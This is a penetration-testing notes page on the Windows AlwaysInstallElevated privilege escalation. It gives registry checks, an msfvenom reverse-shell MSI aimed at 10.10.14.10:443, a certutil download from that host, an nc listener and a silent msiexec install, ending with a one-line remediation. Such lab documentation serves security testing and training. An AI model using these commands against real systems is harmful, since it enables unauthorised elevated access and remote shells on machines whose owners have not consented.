---
description: Detect and exploit AlwaysInstallElevated MSI misconfiguration for Windows local privilege escalation.
icon: box-open
hidden: true
noIndex: true
noRobotsIndex: true
tags:
  - alwaysinstallelevated
  - windows-privilege-escalation
  - msi-abuse
layout:
  tags:
    visible: false
---

# AlwaysInstallElevated Windows Privilege Escalation

`AlwaysInstallElevated` is a dangerous Windows policy that allows a non-administrator user to install MSI packages with elevated privileges when both the current-user and local-machine registry keys are enabled.

## Detection

The finding is exploitable when both values return `1`:

```powershell
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

<figure><img src="../../.gitbook/assets/image (2332).png" alt="AlwaysInstallElevated registry keys enabled"><figcaption></figcaption></figure>

## Create the MSI Payload

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.10 LPORT=443 --platform windows -a x64 -f msi -o reverse.msi
```

## Transfer the MSI

```powershell
certutil.exe -f -urlcache -split http://10.10.14.10/reverse.msi reverse.msi
```

<figure><img src="../../.gitbook/assets/image (2333).png" alt="MSI payload transferred to the Windows target"><figcaption></figcaption></figure>

## Execute the Installer

Start the listener first:

```bash
rlwrap nc -nlvp 443
```

Install the MSI silently:

```powershell
msiexec /quiet /qn /i reverse.msi
```

<figure><img src="../../.gitbook/assets/image (2334).png" alt="Elevated shell received after MSI execution"><figcaption></figcaption></figure>

## Key Points

* Both registry keys must be enabled.
* The MSI runs with elevated privileges.
* Remediate by disabling the policy and monitoring abnormal MSI installations.
